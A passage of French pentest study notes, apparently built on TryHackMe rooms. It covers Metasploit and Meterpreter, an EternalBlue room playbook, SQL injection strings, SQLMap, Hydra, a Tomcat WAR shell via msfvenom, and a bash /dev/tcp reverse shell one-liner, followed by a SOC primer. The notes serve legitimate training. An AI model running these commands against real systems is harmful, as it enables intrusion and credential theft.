- **Détection** : règle **YARA** qui cherche le motif `file://...!` dans les emails ; ou **Wireshark** (voir la requête SMB sortante avec le hash tronqué).
- **Remédiation** : appliquer le **patch Microsoft** (Patch Tuesday de février 2024). Sensibiliser les utilisateurs (ne pas cliquer les liens d'emails non sollicités). Filtrer le SMB sortant au pare-feu.

> **En cyber :** exemple parfait d'attaque **credential leak** par email, très basse complexité et fort impact. Le vol de hash netNTLMv2 puis crackage (ou relay) est une technique de base du pentest interne AD. Et note le double regard **offensif + défensif** (YARA, patch), exactement l'état d'esprit AppSec/défense que vise ton cap.

---

#### Metasploit (le framework d'exploitation)

**Définition (entretien) :** Metasploit est **le framework d'exploitation le plus utilisé**. Il couvre toutes les phases d'un pentest : reconnaissance, scan, exploitation, post-exploitation. Deux versions : **Pro** (commerciale, interface graphique) et **Framework** (open-source, ligne de commande), celle qu'on utilise.

**Analogie :** une caisse à outils géante avec des milliers d'exploits prêts à l'emploi, rangés par cible. Tu choisis l'outil (l'exploit), tu règles quelques boutons (les options), tu tires.

**Les 3 mots à ne jamais confondre (entretien) :**

| Terme | Définition |
|---|---|
| **Vulnérabilité** | La faille dans le système cible (bug, mauvaise config, erreur de logique) |
| **Exploit** | Le code qui EXPLOITE la faille (ouvre la porte) |
| **Payload** | Le code qui S'EXÉCUTE sur la cible APRÈS l'exploit (un shell, une backdoor, une commande) |

**msfconsole** = l'interface principale, le terminal de Metasploit. On la lance avec `msfconsole`.

**Les types de modules :**

| Module | Rôle |
|---|---|
| **Exploit** | Profite d'une vulnérabilité |
| **Payload** | S'exécute sur la cible (shell, backdoor...) |
| **Auxiliary** | Support : scanners, fuzzers, sniffers (pas d'exploitation directe) |
| **Encoder** | Encode le payload pour tenter d'échapper à un antivirus (signature) |
| **Evasion** | Tente activement de contourner l'antivirus |
| **NOP** | "No Operation", du bourrage pour aligner la taille du payload |
| **Post** | Post-exploitation (une fois l'accès obtenu) |

**Payloads single vs staged (question piège) :**
- **Single (inline)** : payload autonome, envoyé en un bloc. Notation avec `_` : `generic/shell_reverse_tcp`.
- **Staged** : envoie d'abord un petit **stager** qui télécharge ensuite le reste (le **stage**). Notation avec `/` : `windows/x64/shell/reverse_tcp`.
- Le repère : `_` entre shell et reverse = single ; `/` = staged.

**Le workflow de base (par cœur) :**
```
msfconsole                                       # lancer
search ms17-010                                  # trouver un module (par CVE, nom, plateforme)
use exploit/windows/smb/ms17_010_eternalblue     # sélectionner (ou use <numéro>)
show options                                     # voir les paramètres à régler
set RHOSTS 10.10.10.10                            # régler la cible
set LHOST <ton_ip>                                # ton IP (pour le reverse shell)
exploit                                          # lancer (alias : run)
```

**Les paramètres à connaître :**

| Paramètre | Signification |
|---|---|
| `RHOSTS` | Remote host : l'IP de la **cible** (accepte /24, plages, `file:`) |
| `RPORT` | Remote port : le port de la cible |
| `LHOST` | Localhost : **ton** IP (machine attaquante) |
| `LPORT` | Local port : le port d'écoute de ton reverse shell |
| `PAYLOAD` | Le payload à utiliser |
| `SESSION` | L'ID d'une session existante (pour les modules post) |

**Régler et le piège du contexte :**
- `set PARAM valeur` (régler), `unset PARAM` / `unset all` (effacer).
- `setg PARAM valeur` : régler en **global**, la valeur survit quand tu changes de module (`unsetg` pour l'effacer).
- **Contexte :** Metasploit fonctionne par contexte. Si tu fais `use` d'un autre module, les paramètres réglés avec `set` (pas `setg`) sont **perdus**. Piège classique.

**Commandes utiles :** `show payloads` (payloads compatibles), `info` (détails du module), `check` (teste si vulnérable **sans** exploiter), `back` (sortir du contexte), `search type:auxiliary telnet` (recherche filtrée).

**Les 5 prompts (savoir où tu es) :**

| Prompt | Où tu es |
|---|---|
| `root@ip...:#` | Terminal Linux normal (pas de commandes Metasploit) |
| `msf6 >` | Console Metasploit, sans contexte |
| `msf6 exploit(...) >` | Dans le contexte d'un module |
| `meterpreter >` | Un agent Meterpreter tourne sur la cible |
| `C:\Windows\system32>` | Un shell **sur la cible** (les commandes s'exécutent là-bas) |

**Les sessions :** une session = un canal de communication ouvert avec la cible après exploitation.
- `background` (ou Ctrl+Z) : mettre la session en fond, revenir à msfconsole.
- `sessions` : lister les sessions actives.
- `sessions -i <numéro>` : reprendre l'interaction avec une session.

> **En cyber :** Metasploit est LE couteau suisse offensif. Le **rank** d'un exploit indique sa fiabilité, mais un "excellent" peut échouer et un "low" réussir. Attention : certains exploits (comme EternalBlue) peuvent **planter la cible** (BSOD), à manier avec précaution même en lab, et jamais hors d'un système autorisé.

---

#### Meterpreter (l'agent de post-exploitation)

**Définition (entretien) :** Meterpreter est le **payload avancé** de Metasploit. Une fois l'exploit réussi, il te donne un agent qui vit **dans la mémoire** de la cible (pas de fichier sur le disque, donc discret) et t'offre un jeu de commandes riche pour piller, élever tes privilèges et rebondir.

**Le prompt `meterpreter >` veut dire que tu contrôles la cible.** Ses commandes ne sont ni du Linux ni du Windows, c'est un langage à lui.

**Reconnaissance : où suis-je et qui suis-je**

| Commande | Ce qu'elle fait | Exemple |
|---|---|---|
| `sysinfo` | OS, architecture (x86/x64), nom de la machine, domaine | `sysinfo` |
| `getuid` | Sous quel compte tourne l'agent | `getuid` |
| `getprivs` | Les privilèges du compte courant | `getprivs` |
| `ps` | Liste tous les processus (PID, arch, compte propriétaire) | `ps` |
| `pwd` / `ls` | Dossier courant et son contenu, côté cible | `ls` |
| `ipconfig` / `route` | Config réseau de la cible (utile pour le pivot) | `ipconfig` |

**Manipuler les fichiers (entre ta machine et la cible)**

| Commande | Sens | Exemple |
|---|---|---|
| `cat` | Lire un fichier de la cible | `cat "c:\\flag1.txt"` |
| `download` | Cible → ta machine | `download "c:\\loot\\notes.txt"` |
| `upload` | Ta machine → cible | `upload monoutil.exe "c:\\temp\\"` |
| `search -f` | Chercher un fichier sur la cible | `search -f flag*.txt` |
| `edit` | Éditer un fichier sur la cible | `edit fichier.txt` |

> **`search -f flag*.txt` est le réflexe pour trouver un flag** sans connaître son chemin exact. Il balaie tout le disque et te donne l'emplacement.

**Élévation et vol d'identifiants**

| Commande | Ce qu'elle fait | Note |
|---|---|---|
| `getsystem` | Tente d'obtenir `NT AUTHORITY\SYSTEM` (le root de Windows) | Échoue parfois, dépend du contexte |
| `hashdump` | Extrait les hash NTLM de tous les comptes (base SAM) | Nécessite les privilèges SYSTEM |
| `load kiwi` puis `creds_all` | Charge Mimikatz, extrait mots de passe et tickets en mémoire | Le gros calibre |

**Gérer la session**

| Commande | Ce qu'elle fait |
|---|---|
| `shell` | Ouvre un vrai `cmd.exe` **sur la cible** (le prompt devient `C:\...>`) |
| `background` (ou Ctrl+Z) | Renvoie l'agent en fond, retour à `msf6 >` |
| `migrate <PID>` | Déplace l'agent dans un autre processus |
| `exit` | Ferme la session |

---

#### `migrate` : pourquoi et vers quoi

**Le problème :** ton agent Meterpreter vit dans le processus créé par l'exploit. Ce processus peut être **instable** ou **se fermer**, et ta session meurt avec lui. `migrate` déplace l'agent dans un processus plus sûr.

**Vers quel processus migrer (la vraie règle, pas un numéro) :** choisis dans la sortie de `ps` un processus qui est à la fois :
1. De la **même architecture** que le système (x64 sur un Windows 64 bits)
2. Détenu par **`NT AUTHORITY\SYSTEM`** (pour garder les privilèges max)
3. **Stable et permanent**, c'est-à-dire un service système qui ne se ferme pas

Bons candidats classiques : **`spoolsv.exe`** (spouleur d'impression), `services.exe`, `lsass.exe`, `winlogon.exe`.

```
ps                      # repérer le PID du processus cible dans la liste
migrate 532             # 532 est un EXEMPLE, ton PID sera different a chaque boot
```

> **Le piège que Gemini n'explique pas :** le PID `532` n'est **pas** une donnée à mémoriser. Il change à chaque redémarrage de la machine. Ce qui se retient, c'est "je migre vers un `spoolsv.exe` en SYSTEM x64", puis je lis son PID **dans ma propre sortie `ps`** du moment.

---

#### Playbook : la salle Blue (EternalBlue / MS17-010)

> La méthode complète, dans l'ordre, pour répondre aux questions de la salle **sans guide**. C'est ce workflow qu'il faut avoir sous les yeux, pas les réponses.

**Étape 1 — Scanner la cible**
```
nmap -sV -p- -T4 <IP_CIBLE> -oN blue_scan.txt
```

> **Question "combien de ports ouverts sous 1000 ?"** : lance le scan, puis **compte les lignes `open` dont le numéro de port est inférieur à 1000**. Le scan par défaut (`nmap <IP>`) couvre déjà les 1000 ports les plus courants, ce qui suffit pour cette question précise. Tu peux aussi cibler : `nmap -p1-1000 <IP>` puis compter les `open`.

**Étape 2 — Identifier la vulnérabilité**
```
nmap -p 445 --script vuln <IP_CIBLE>
```

> **Question "à quoi la machine est-elle vulnérable ?" (format `ms??-???`)** : le script `vuln` de nmap teste les failles connues et affiche en clair `smb-vuln-ms17-010: VULNERABLE`. La réponse au format demandé est donc **ms17-010**. C'est la méthode, pas un devinage.

**Étape 3 — Exploiter avec Metasploit**
```
msfconsole
search ms17-010
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS <IP_CIBLE>
set LHOST <TON_IP_VPN>          # ton IP tun0, PAS ton IP locale
exploit
```

> **Le piège LHOST :** en VPN TryHackMe, `LHOST` doit être ton IP `tun0` (celle du VPN), pas `eth0`. Sinon le reverse shell ne revient jamais. Vérifie avec `ip a` et regarde l'interface `tun0`.

**Étape 4 — Stabiliser la session**

L'exploit ouvre parfois un simple shell, pas un Meterpreter. Si besoin, le mettre en fond (`Ctrl+Z`) et le convertir, puis :
```
ps                              # trouver un spoolsv.exe en SYSTEM x64
migrate <PID_trouve>            # stabiliser l'agent
getuid                          # confirmer NT AUTHORITY\SYSTEM
```

**Étape 5 — Piller (loot)**
```
hashdump                        # extraire les hash NTLM de tous les comptes
```

Le hashdump donne des lignes au format :
```
Utilisateur:RID:LMhash:NThash:::
```
- Le **premier** hash (souvent `aad3b435...`) est la partie **LM**, désactivée, à ignorer.
- Le **second** est le **NTHash**, celui qu'on casse.

**Étape 6 — Casser le mot de passe (hors ligne)**

On isole le NTHash et on le passe à John au format `NT` (déjà documenté dans la section John) :
```
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

> Le mot de passe qui en sort, **je ne le note pas ici**. Une valeur de flag ou de mot de passe ne resservira jamais, et publier du contenu de salle active est interdit par TryHackMe. C'est la méthode qui se garde.

**Étape 7 — Trouver les flags**

Trois flags, cachés à des emplacements qui **enseignent où un attaquant fouille** sur Windows :

| Flag | Emplacement | Ce que ça enseigne |
|---|---|---|
| 1 | Racine du disque `C:\` | Le premier endroit qu'on regarde après un accès |
| 2 | `C:\Windows\System32\config\` | Là où vit la base **SAM** (les mots de passe Windows) |
| 3 | `C:\Users\<user>\Documents\` | Les documents personnels, zone de pillage classique |

Réflexe pour les localiser sans connaître le nom exact :
```
search -f flag*.txt
```

> **Le piège cmd vs Meterpreter (vécu dans la salle) :** dans un `shell` Windows, `cat` **n'existe pas**, c'est `type` :
> ```
> type C:\Users\Jon\Documents\flag3.txt
> ```
> `cat` marche dans Meterpreter, `type` marche dans `cmd.exe`. Confondre les deux donne `'cat' is not recognized`.

**Ce que la salle Blue enseigne, au-delà des flags**
- **EternalBlue (MS17-010)** exploite une faille du protocole **SMBv1** de Windows, volée à la NSA et publiée par les Shadow Brokers en 2017. C'est le moteur des rançongiciels **WannaCry** et **NotPetya**.
- **Où Windows range les mots de passe :** dans la base **SAM** (`C:\Windows\System32\config\`) sur le disque, et en mémoire vive via le processus **`lsass.exe`** (la cible de Mimikatz).
- **Défense :** désactiver SMBv1, appliquer le patch MS17-010 (mars 2017), segmenter le réseau. Une machine encore vulnérable en 2026 est une faute de gestion des correctifs.

---

### Web : applications, bases de données et outils offensifs (module 8)

> Le module central pour ta cible AppSec / sécurité IA. Tout ce qui suit sert en entretien : sache l'expliquer avec tes mots ET montrer la commande.

#### Comment marche une application web (Web Application Basics)

**Le modèle client-serveur :** ton navigateur (le **client**) envoie une **requête HTTP**, le **serveur** renvoie une **réponse HTTP** (la page, des données). HTTP en clair, **HTTPS** chiffré par TLS.

| Côté | Où ça tourne | Technologies | Sécurité |
|---|---|---|---|
| **Client (front-end)** | Dans le navigateur | HTML (structure), CSS (style), **JavaScript** (comportement) | Les contrôles ici sont **cosmétiques**, tout se contourne |
| **Serveur (back-end)** | Sur le serveur distant | PHP, Python, Node, **SQL** | C'est ICI que la vraie validation doit se faire |

> **La règle d'or de l'AppSec (à sortir en entretien) :** *"Never trust the client."* Tout ce qui vient du navigateur (champs, cookies, paramètres d'URL, en-têtes) peut être modifié par l'utilisateur. Un filtre en JavaScript n'est pas une protection, c'est une suggestion.

**Les briques d'une page :** **HTML** = la structure (le squelette, ex : `<form action="/login" method="POST">`), **CSS** = l'apparence (la peinture), **JavaScript** = le comportement, exécuté dans le navigateur.

**Méthodes HTTP :** `GET` (lire, paramètres dans l'URL), `POST` (envoyer des données dans le corps), `PUT` (mettre à jour), `DELETE` (supprimer).

**Codes de statut à connaître (crucial en énumération) :**

| Code | Sens | En pratique |
|---|---|---|
| `200` | OK | La page existe et est accessible |
| `301/302` | Redirection | La page a bougé (souvent un slash final manquant) → suivre avec `-L` (curl) ou `-r` (Gobuster) |
| `401` | **Unauthorized** | La page existe mais exige une **authentification** (login). C'est le code de l'**authentification HTTP basique** |
| `403` | Forbidden | La page existe mais l'accès est **interdit**, même avec un login |
| `404` | Not Found | La page n'existe pas |
| `500` | Erreur serveur | Le serveur a planté (parfois révélateur d'une injection en cours) |

> **401 vs 403 (question d'entretien) :** `401` = "je ne sais pas qui tu es, identifie-toi" (une porte avec une serrure : tu peux tenter une clé). `403` = "je sais qui tu es, et c'est non" (la porte est murée). Le `401` est bien plus intéressant : il y a un login à forcer.

**Authentification HTTP basique (Basic Auth) :**
- Quand un répertoire renvoie `401`, le navigateur affiche une **fenêtre login/mot de passe**, et la réponse contient l'en-tête `WWW-Authenticate: Basic`.
- **Le vérifier :** `curl -I http://IP/protected/` (l'option `-I` montre les en-têtes → tu verras `WWW-Authenticate: Basic realm="..."`).
- **S'authentifier :** `curl -u utilisateur:motdepasse http://IP/protected/`
- **Le brute-forcer** avec Hydra (module `http-get`) :
```
hydra -l admin -P /usr/share/wordlists/rockyou.txt IP http-get /protected/
```
> **En cyber :** un `401` sur un répertoire, c'est une invitation à deviner ou à brute-forcer les identifiants. C'est très souvent la vraie porte d'entrée d'un challenge, bien plus qu'une page `200` en accès libre.

**Cookies et sessions :** HTTP est "sans mémoire". Pour te reconnaître d'une page à l'autre, le serveur te donne un **cookie de session** (ex : `PHPSESSID`). Voler ce cookie = usurper la session (*session hijacking*).

**Les DevTools (F12), ton premier outil :** l'**Inspecteur/DOM** (lire et modifier la page en direct), l'onglet **Network** (voir les requêtes/réponses), l'onglet **Application/Storage** (cookies, `localStorage`, `sessionStorage`). Réflexe : chercher des infos sensibles laissées dans le code source, les commentaires HTML ou le `localStorage`.

#### JavaScript Essentials

- **Requêtes asynchrones :** `fetch()` et `XMLHttpRequest` permettent au JS d'appeler le serveur sans recharger la page. C'est ce qui alimente les **API**.
- **Stockage navigateur :** `localStorage` (persistant) et `sessionStorage` (le temps de l'onglet). On y trouve souvent des **tokens** mal protégés.
- **JWT (JSON Web Token) :** un jeton d'authentification en 3 parties séparées par des points (`header.payload.signature`), encodées en base64. Le payload est **lisible par tous** (base64, pas chiffré). Se décode d'un coup d'œil sur jwt.io.

**Contournement d'un filtre côté client (technique clé) :**
1. Le formulaire bloque certains caractères via un script JS **local**
2. Remplis-le avec des données **valides** pour passer le filtre JS
3. **Intercepte** la requête avec Burp avant qu'elle parte
4. **Modifie** la valeur interceptée pour injecter ton payload
5. `Forward` : le serveur reçoit le payload, le filtre a été zappé

#### SQL Fundamentals (bases de données)

**Vocabulaire :** une **base de données** contient des **tables** (comme des feuilles Excel), chaque table a des **colonnes** (champs) et des **lignes** (enregistrements). **MySQL** est le SGBD le plus courant en labo.

**Casse :** les **mots-clés** SQL sont insensibles à la casse (`SELECT` = `select`), on les met en MAJUSCULES par convention. Les noms de tables peuvent être sensibles à la casse selon l'OS.

**Les 4 opérations CRUD (par cœur) :**

| Opération | Mot-clé | Exemple |
|---|---|---|
| **C**reate | `INSERT INTO` | `INSERT INTO users (name, pass) VALUES ('bob', '1234');` |
| **R**ead | `SELECT` | `SELECT * FROM users;` (tout) ; `SELECT name FROM users;` (une colonne) |
| **U**pdate | `UPDATE ... SET ... WHERE` | `UPDATE users SET pass = 'new' WHERE id = 1;` |
| **D**elete | `DELETE FROM ... WHERE` | `DELETE FROM users WHERE id = 1;` |

> **DANGER (vécu) :** oublier la clause `WHERE` dans un `UPDATE` ou un `DELETE` applique le changement à **TOUTES les lignes**. `DELETE FROM users;` vide la table entière.

**Filtrer et trier :** `WHERE` (condition), `ORDER BY colonne DESC` (trier), `LIMIT 1` (limiter), `LIKE '%mot%'` (recherche partielle).

**Fonctions utiles (vues en labo) :**

| Fonction | Rôle |
|---|---|
| `COUNT()` | Compter les lignes (`SELECT COUNT(DISTINCT category) FROM tools;`) |
| `CONCAT(a,b)` | Coller des chaînes |
| `GROUP_CONCAT(col SEPARATOR ' & ')` | Regrouper plusieurs lignes en une seule |
| `LENGTH(champ)` | Nombre de caractères |
| `SUBSTRING(champ, début, long)` | Extraire un morceau de texte |
| `SUM()` / `MAX()` / `MIN()` | Somme / maximum / minimum |
| `DISTINCT` | Éliminer les doublons |

**Erreurs et pièges rencontrés :**
- `ERROR 1062 (23000): Duplicate entry` : tu insères un `id` déjà pris (violation de clé primaire). Change l'id.
- **Piège de l'invite `'>` ou `">`** : tu as oublié de fermer un guillemet, MySQL attend la suite. Solution : `Ctrl + C` pour annuler, ou taper le guillemet manquant puis `\c`.

#### Injection SQL (SQLi) — le côté offensif

**Le principe :** quand une appli insère ta saisie **directement** dans une requête SQL sans la nettoyer, tu peux **casser la requête** et en injecter une autre.

**Contournement d'authentification, l'exemple culte :**
```
' OR 1=1 -- -
```
Si le login exécute `SELECT * FROM users WHERE user='SAISIE' AND pass='...'`, ta saisie transforme la requête en `... WHERE user='' OR 1=1 -- -'`. `1=1` est **toujours vrai** et `-- -` **commente** le reste (le contrôle du mot de passe saute). Tu es connecté sans mot de passe.

- **Caractères de commentaire :** `-- -` et `#` annulent la fin de la requête
- **UNION-based :** `UNION SELECT` pour aspirer des données d'autres tables
- **Défense (entretien) :** les **requêtes préparées** (prepared statements / requêtes paramétrées). La donnée n'est jamais mélangée au code SQL. C'est LA réponse à donner.

#### SQLMap (injection SQL automatisée)

Détecte et exploite les injections SQL automatiquement.
```
sqlmap -u "http://CIBLE/page.php?id=1" --batch --dbs            # lister les bases
sqlmap -u "http://CIBLE/page.php?id=1" -D nom_base --tables     # lister les tables
sqlmap -u "http://CIBLE/page.php?id=1" -D nom_base -T users --dump  # extraire (dump)
sqlmap -r request.txt -p username --batch --dump               # depuis une requête Burp (POST/session)
```
- `-u` l'URL avec le paramètre à tester ; `--batch` accepte les choix par défaut ; `-r request.txt` rejoue une requête sauvegardée depuis Burp (indispensable pour le POST et les sessions authentifiées) ; `-p` le paramètre précis ; `-D`/`-T` la base/la table ciblée.

#### Web Services et API (Web Service Basics)

- **API (Application Programming Interface) :** une porte d'entrée qui permet à des programmes de se parler. Une appli web moderne = un front-end qui appelle des **API** en arrière-plan.
- **REST :** le style d'API le plus courant. On agit sur des **ressources** via les méthodes HTTP, les données transitent souvent en **JSON**.
- **Endpoint :** une URL précise de l'API (ex : `/api/users/1`).
- **SOAP :** un ancien style d'API, en XML, plus lourd.

> **En cyber (et pour ton cap IA) :** les applications d'IA exposent leurs modèles via des **API**. Savoir les tester (authentification, autorisations, injection) est exactement le cœur de l'AppSec IA.

#### Burp Suite (le proxy d'interception)

**Ce que c'est :** un **proxy** qui se place entre ton navigateur et le serveur. Il **intercepte**, lit et **modifie** chaque requête. L'outil n°1 du test d'applis web.

**Éditions :** **Community** (gratuite, test manuel), **Professional** (scanner auto + Intruder complet), **Enterprise** (scans serveur automatisés).

**Les modules à connaître :**

| Module | Rôle |
|---|---|
| **Proxy** | Le cœur : intercepter et modifier le trafic |
| **Repeater** | Renvoyer une même requête modifiée, encore et encore, pour tester |
| **Intruder** | Attaque automatisée (brute-force, fuzzing de paramètres) |
| **Target / Scope** | L'arborescence du site + le périmètre autorisé du test |
| **Decoder / Comparer** | Encoder/décoder (base64, URL) et comparer deux réponses |

**Mise en place (les galères classiques) :**
1. **Rediriger le trafic :** l'extension **FoxyProxy** dans le navigateur, pointée sur `127.0.0.1:8080`.
2. **Certificat pour le HTTPS :** sinon erreurs TLS. Aller sur `http://burp/cert`, télécharger `cacert.der`, l'importer dans Firefox (Préférences → Certificats) et cocher "Faire confiance à cette CA".
3. **Scope :** ajouter la cible dans Target → Add to Scope pour ne pas noyer Burp dans le trafic parasite.

**Le flux type :** `Intercept ON` → action dans le navigateur → la requête est capturée → tu la modifies → `Forward`, ou envoi vers **Repeater** (`Ctrl+R`) pour jouer avec.

#### Hydra (brute-force d'authentification)

Teste des milliers de mots de passe contre un service de login.
```
hydra -l admin -P /usr/share/wordlists/rockyou.txt CIBLE ssh -t 4    # SSH
hydra -L users.txt -P rockyou.txt CIBLE ftp                          # FTP
```
- `-l` un seul login / `-L` une liste ; `-p` un seul mot de passe / `-P` une liste ; `-t 4` nombre de tâches parallèles.

**Formulaire web (le plus dur), format `chemin:corps:échec` :**
```
hydra -l admin -P rockyou.txt CIBLE http-post-form "/login.php:user=^USER^&pass=^PASS^:F=Invalid" -vV
```

**Tableau de déblocage Hydra (tes vraies galères) :**

| Blocage | Cause | Solution |
|---|---|---|
| Tout réussit d'un coup (faux positifs) | La chaîne d'échec `F=` est absente ou fausse | Copier le message EXACT affiché après un mauvais login dans `F=` |
| Variables non remplacées | Mauvais délimiteurs | Utiliser `^USER^` et `^PASS^` en MAJUSCULES |
| Session / CSRF | Le formulaire exige un cookie ou un token | Ajouter `:H=Cookie: PHPSESSID=xyz` |
| Le shell casse la commande | `&` interprété par le terminal | Entourer tout le bloc du formulaire de `"..."` |
| Blocage d'IP (rate-limiting) | Trop de threads | Réduire : `-t 1` |

#### Nikto (scanner de vulnérabilités web)

**Ce que c'est :** un scanner qui teste automatiquement un serveur web contre des milliers de problèmes connus (fichiers dangereux, versions obsolètes, configs par défaut, fichiers de documentation, répertoires sensibles). Très **bruyant** (facile à détecter), mais rapide pour un premier état des lieux.

**Syntaxe de base :**
```
nikto -h http://IP:PORT
```

**Avec un chemin précis ET des identifiants (authentification HTTP basique) :**
```
nikto -h http://IP:PORT/manager/html -id utilisateur:motdepasse
```
- `-h` : la cible (host + port + chemin)
- `-id user:pass` : les **identifiants** pour passer l'authentification. Indispensable quand la zone est protégée (ex : le **Manager de Tomcat**, protégé par login)
  - **Piège vicieux :** avec de **faux** identifiants (ou le placeholder `utilisateur:motdepasse` laissé tel quel), la zone protégée renvoie `401` et Nikto ne scanne que le contenu **public** → sortie incomplète et comptages faux. Mets TOUJOURS les vrais identifiants trouvés, sinon tu comptes sur une sortie tronquée.
- `-p PORT` : préciser le port s'il n'est pas dans l'URL
- `-o rapport.txt` : sauvegarder le rapport

**Lire la sortie :** chaque ligne qui commence par `+` est une **trouvaille**. Nikto y liste les fichiers découverts, les en-têtes manquants, les **fichiers de documentation**, les versions vulnérables. Pour une question du type "combien de fichiers de documentation", compte les lignes `+` qui pointent vers de la doc (souvent sous `/docs/`).
> **Version du serveur :** la ligne `+ Server:` donne la bannière/version du serveur web. Ex : `+ Server: Apache-Coyote/1.1` → la réponse est `Apache-Coyote/1.1`.

> **En cyber :** Nikto brille sur une appli comme le **Manager de Tomcat**. Il révèle les fichiers de doc, les exemples et les chemins par défaut qui trahissent la version et ouvrent des pistes (déploiement d'un `.war` malveillant pour obtenir un shell).

#### Exploiter Tomcat via le Manager (WAR malveillant) avec Metasploit

**L'idée :** le **Manager de Tomcat** (`/manager/html`) permet de déployer des applications au format **`.war`**. Avec les identifiants du Manager, tu déposes un `.war` **malveillant** qui te renvoie un shell. C'est la chaîne web → système la plus classique sur Tomcat.

**Avec Metasploit (module tout prêt) :**
```
msfconsole
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS <IP>
set RPORT <port_tomcat>
set HttpUsername <user_manager>
set HttpPassword <pass_manager>
set LHOST <ton_IP_attaquant>
exploit
```
- `HttpUsername` / `HttpPassword` : les identifiants du Manager (indispensables, pas de placeholder)
- `LHOST` : **TON** IP (celle de l'attaquant, via `ip addr`), pour que le shell revienne
- `TARGETURI` : par défaut `/manager`, à ajuster si besoin

**Une fois la session ouverte :**
- `whoami` (ou `getuid` en Meterpreter) : sous quel utilisateur tourne ton shell. Souvent l'utilisateur **`tomcat`** (compte de service), parfois `root` si Tomcat est mal configuré.
- Ensuite : énumération locale, élévation de privilèges, loot.

> **En cyber (à comprendre, pas juste à taper) :** ce que Metasploit automatise, tu dois savoir le faire à la main pour le CPTS et l'OSCP : générer le `.war` avec `msfvenom -p java/jsp_shell_reverse_tcp LHOST=... LPORT=... -f war -o shell.war`, le déployer via le Manager, lancer `nc -lvnp <port>`, puis visiter l'URL de l'appli déployée pour déclencher le shell.

#### Shells : reverse, bind et stabilisation TTY

**La différence (question d'entretien classique) :**
- **Reverse shell :** la **cible se connecte à TOI**. Tu écoutes, elle vient. Passe les pare-feu car c'est du trafic **sortant**. Le plus courant.
- **Bind shell :** la **cible ouvre un port** et t'attend, tu t'y connectes. Souvent bloqué par les pare-feu entrants.

```
# Sur TA machine : l'écouteur
nc -lvnp 4444

# Sur la CIBLE : reverse shell bash
bash -i >& /dev/tcp/TON_IP/4444 0>&1
```

**Stabiliser un shell (indispensable : un shell nc brut n'a ni flèches ni Ctrl+C sûr) :**
```
# 1. Obtenir un vrai terminal (PTY) via Python
python3 -c 'import pty; pty.spawn("/bin/bash")'
# 2. Ctrl+Z pour suspendre
# 3. Configurer le terminal local et revenir au shell
stty raw -echo; fg
# 4. Réparer l'affichage
export TERM=xterm
```
> **Pourquoi c'est vital :** sans stabilisation, un `Ctrl+C` malheureux **tue ta connexion** et tu perds l'accès. Avec, tu retrouves un vrai shell (historique, flèches, tab).

> **Rappel Gobuster** (déjà détaillé plus haut) : `gobuster dir` pour les répertoires cachés, `gobuster vhost` pour les sous-domaines virtuels. Options vues en Web : `-x php,html,txt` (extensions), `-b 404,403` (masquer ces codes), `-r` (suivre les redirections).

---

### Défense : SOC, forensics, réponse à incident, logs (module 10)

> Fin du côté offensif, début du côté **bleu**. Ici on ne casse plus, on **détecte, analyse et répond**. C'est le métier SOC / DFIR, et c'est là que se trouvent le plus de postes juniors (analyste SOC L1). Cette fiche est faite pour répondre AUX QUESTIONS des rooms, pas seulement les résumer : chaque piège rencontré est noté.

#### Introduction à la sécurité défensive (Intro to Defensive Security)

**L'idée en une phrase :** la sécurité défensive protège les systèmes, là où l'offensive les attaque. Deux missions : **empêcher** les intrusions ET **détecter/répondre** quand elles arrivent.

**Analogie :** l'offensif est le cambrioleur qui teste toutes les portes ; le défensif est l'équipe de sécurité du bâtiment (gardiens, caméras, rondes, enquête après un vol).

**Les grandes tâches de la blue team :**
- **Sensibilisation (security awareness)** : former les employés (le maillon faible, ex. le phishing).
- **Gestion des accès (DLP, IAM)** : limiter qui accède à quoi.
- **Journalisation et monitoring (logging & monitoring)** : tout enregistrer pour voir l'anormal.
- **Trois grands domaines à connaître :**
  - **SOC** (Security Operations Center) : la tour de contrôle qui surveille en continu.
  - **Threat Intelligence** : renseigner sur les attaquants (qui ? quels outils ? quelles cibles ?), pour anticiper. Une info sur une menace = **IOC** (Indicator of Compromise).
  - **DFIR** (Digital Forensics & Incident Response) : enquêter et réagir après un incident.

**Exercice FakeBank (le lab d'intro) :** on joue un analyste SOC. On repère une attaque **brute force** ciblant l'utilisateur `dave.saunders`, on **verrouille le compte**, on enrichit la threat intel avec le groupe d'attaquants (ex. *ShadowFigures*), et on génère un rapport d'incident (ex. `SOC-2026-XXX`). La logique à retenir : **identifier → contenir → enrichir → documenter.**

> **En entretien :** sais dire la différence red team / blue team, et cite les 3 piliers défensifs : **SOC, Threat Intelligence, DFIR**.

#### SOC Fundamentals (le centre des opérations de sécurité)

**Définition :** un SOC est une équipe (souvent 24/7) qui surveille, détecte, analyse et répond aux menaces. On l'analyse toujours par **3 piliers : People, Process, Technology** (Personnes, Processus, Technologie).

**Les niveaux d'analystes (à connaître par cœur, question classique) :**

| Niveau | Rôle |
|---|---|
| **L1 – Triage** | Reçoit les alertes, tri initial, écarte les faux positifs, escalade les vrais |
| **L2 – Investigation** | Analyse en profondeur les alertes escaladées, corrèle les données |
| **L3 – Threat Hunting** | Chasse proactive des menaces (avant même l'alerte), forensics avancé |
| **SOC Manager** | Pilote l'équipe, la stratégie, le reporting vers la direction |

**La matrice des 5 W (le tri d'alerte / alert triage) :** face à une alerte, on répond à 5 questions.

| Dimension | Ce qu'on cherche | Exemple de lab |
|---|---|---|
| **What?** | Nature de l'activité | Scan de ports, malware |
| **When?** | Horodatage précis | 12 juin 2024, 17:24 |
| **Where?** | Hôte / IP de destination | IP `10.0.0.3` |
| **Who?** | Source (utilisateur / système) | Nessus, IP `10.0.0.8` |
| **Why?** | Raison (légitime *Intended* vs malveillante) | Scan planifié par l'équipe vuln |

- **Piège vrai/faux positif (rencontré) :** un scan de ports venant de `10.0.0.8` (Nessus) semblait malveillant mais était un **scan légitime planifié** par l'équipe d'évaluation des vulnérabilités (*Intended*). **Correction : toujours croiser une alerte avec le planning de sécurité interne AVANT d'isoler une IP.** Un vrai positif = activité réellement malveillante ; un faux positif = alerte déclenchée sur une activité bénigne.
- **Data sources d'un SOC :** logs endpoints, logs réseau (firewall, proxy), IDS/IPS, threat intel feeds, tout centralisé dans un **SIEM**.

> **En entretien :** People/Process/Technology + les niveaux L1/L2/L3 + savoir expliquer le tri d'une alerte avec les 5 W. C'est LE poste junior visé.

#### Digital Forensics Fundamentals (investigation numérique)

